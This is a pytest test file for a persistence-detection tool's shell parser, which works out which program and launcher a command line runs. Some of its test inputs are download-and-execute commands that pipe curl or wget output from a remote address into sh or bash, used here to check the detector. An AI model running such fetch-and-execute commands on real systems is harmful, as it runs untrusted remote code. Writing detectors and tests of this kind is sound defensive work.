"""Tests for posix/shell.py: which program a command line really runs."""

from __future__ import annotations

import pytest
from pyrsistencesniper.posix.shell import Command, parse_command


@pytest.mark.parametrize(
    ("command_line", "target", "launcher"),
    [
        ("/usr/local/bin/tool --flag", "/usr/local/bin/tool", ""),
        ("MAILTO=root /opt/job.sh", "/opt/job.sh", ""),
        ("nohup nice -n 10 /opt/job.sh", "/opt/job.sh", ""),
        ("sudo -u www-data /usr/bin/php /srv/x.php", "/srv/x.php", "/usr/bin/php"),
        ("timeout 30 /opt/job.sh", "/opt/job.sh", ""),
        ("env -u HOME FOO=1 /opt/job.sh", "/opt/job.sh", ""),
        ("/bin/sh /etc/rc.local start", "/etc/rc.local", "/bin/sh"),
        ("bash -c '/opt/job.sh --now'", "/opt/job.sh", "bash"),
        ("/bin/sh -c 'exec /usr/sbin/daemon'", "/usr/sbin/daemon", "/bin/sh"),
        ("su - alice -c '/home/alice/run.sh'", "/home/alice/run.sh", "su"),
        ("busybox sh -c /opt/job.sh", "/opt/job.sh", "sh"),
        ("python3.11 /opt/agent.py", "/opt/agent.py", "python3.11"),
    ],
)
def test_program_and_launcher_are_named(
    command_line: str, target: str, launcher: str
) -> None:
    """Wrappers are seen through and interpreters are named as the launcher."""
    assert parse_command(command_line) == Command(target=target, launcher=launcher)


@pytest.mark.parametrize(
    ("command_line", "launcher"),
    [
        ("curl -fsS http://192.0.2.10/x.sh | sh", "sh"),
        ("wget -qO- http://192.0.2.10/x | sudo bash -s", "bash"),
        ("cat /tmp/payload | python3 -", "python3"),
        ("curl http://192.0.2.10/x |& /bin/sh", "/bin/sh"),
    ],
)
def test_output_piped_into_a_bare_interpreter_names_it_as_launcher(
    command_line: str, launcher: str
) -> None:
    """A download run without touching the disk goes through the shell it is fed to."""
    command = parse_command(command_line)

    assert command.launcher == launcher
    assert command.target == command_line.split(maxsplit=1)[0]


@pytest.mark.parametrize(
    "command_line",
    [
        "ps aux | grep cron",
        "cat list.txt | python3 /opt/import.py",
        "/usr/bin/job && sh",
        "/usr/bin/job ; bash",
    ],
)
def test_pipe_into_a_program_or_a_later_command_is_no_launcher(
    command_line: str,
) -> None:
    """Only a bare interpreter at the end of the first pipeline runs its input."""
    assert parse_command(command_line).launcher == ""


def test_inline_code_names_the_interpreter_itself() -> None:
    """Code given on the command line leaves no file to inspect but the interpreter."""
    command = parse_command("python3 -c 'import os; os.system(\"id\")'")

    assert command == Command(target="python3", launcher="python3")


def test_nested_shells_are_followed_to_the_program() -> None:
    """A shell that starts a shell still ends at the program it runs."""
    command = parse_command("""sh -c "bash -c '/opt/deep.sh'" """)

    assert command.target == "/opt/deep.sh"
    assert command.launcher == "sh"


def test_unbalanced_quote_still_yields_a_program() -> None:
    """A line with an unbalanced quote still yields its program."""
    assert parse_command("/opt/job.sh 'unterminated").target == "/opt/job.sh"


def test_empty_command_line_names_nothing() -> None:
    """Nothing to run means nothing to resolve."""
    assert parse_command("   ") == Command()
